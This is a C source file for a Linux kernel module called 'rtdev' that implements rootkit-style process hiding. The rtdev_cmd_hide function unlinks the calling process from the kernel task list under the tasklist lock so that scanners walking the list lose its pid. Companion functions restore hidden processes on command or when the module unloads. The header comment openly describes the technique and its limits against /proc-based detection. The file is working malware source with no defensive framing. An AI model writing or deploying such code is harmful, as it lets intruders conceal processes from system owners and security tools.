/* SPDX-License-Identifier: MIT
 * 605/607. This kernel has no CONFIG_KPROBES and no ftrace, so hiding is
 * tasklist-unlink only: for_each_process()-based scanners lose the pid,
 * /proc readdir (pid IDR) still lists it. Documented, not silently degraded.
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/pid.h>
#include <linux/list.h>
#include <linux/spinlock.h>

#include "rtdev.h"

static s32 rtdev_hid[RTDEV_MAX_TASKS];
static int rtdev_hid_n;

static bool rtdev_pid_hidden_locked(s32 pid, int *slot)
{
	int i;
	for (i = 0; i < rtdev_hid_n; i++) {
		if (rtdev_hid[i] == pid) {
			if (slot) *slot = i;
			return true;
		}
	}
	return false;
}

static void rtdev_hidden_drop(int slot)
{
	rtdev_hid[slot] = rtdev_hid[rtdev_hid_n - 1];
	rtdev_hid_n--;
}

long rtdev_cmd_hide(void)
{
	struct task_struct *leader = current->group_leader;
	struct task_struct *init = (struct task_struct *)rtdev_ks.init_task;
	unsigned long flags;

	if (!init) return -EOPNOTSUPP;

	write_lock_irqsave((rwlock_t *)rtdev_ks.tasklist_lock, flags);
	if (rtdev_pid_hidden_locked(current->tgid, NULL)) {
		write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);
		return 0;
	}
	if (rtdev_hid_n >= RTDEV_MAX_TASKS) {
		write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);
		return -ENOSPC;
	}
	if (!list_empty(&leader->tasks))
		list_del_rcu(&leader->tasks);
	rtdev_hid[rtdev_hid_n++] = current->tgid;
	write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);

	RTDEV_LOG(RTDEV_NAME ": hidden pid %d\n", current->tgid);
	return 0;
}

long rtdev_cmd_recover(void)
{
	struct task_struct *init = (struct task_struct *)rtdev_ks.init_task;
	unsigned long flags;
	int slot;

	write_lock_irqsave((rwlock_t *)rtdev_ks.tasklist_lock, flags);
	if (!rtdev_pid_hidden_locked(current->tgid, &slot)) {
		write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);
		return 0;
	}
	list_add_tail_rcu(&current->group_leader->tasks, &init->tasks);
	rtdev_hidden_drop(slot);
	write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);

	RTDEV_LOG(RTDEV_NAME ": recovered pid %d\n", current->tgid);
	return 0;
}

void rtdev_proc_exit(void)
{
	struct task_struct *init = (struct task_struct *)rtdev_ks.init_task;
	unsigned long flags;
	int i;

	if (!init) return;

	write_lock_irqsave((rwlock_t *)rtdev_ks.tasklist_lock, flags);
	for (i = 0; i < rtdev_hid_n; i++) {
		struct pid *pid = find_pid_ns(rtdev_hid[i], &init_pid_ns);
		struct task_struct *t = pid ? pid_task(pid, PIDTYPE_PID) : NULL;

		if (!t || !t->group_leader) continue;
		list_add_tail_rcu(&t->group_leader->tasks, &init->tasks);
	}
	rtdev_hid_n = 0;
	write_unlock_irqrestore((rwlock_t *)rtdev_ks.tasklist_lock, flags);
}
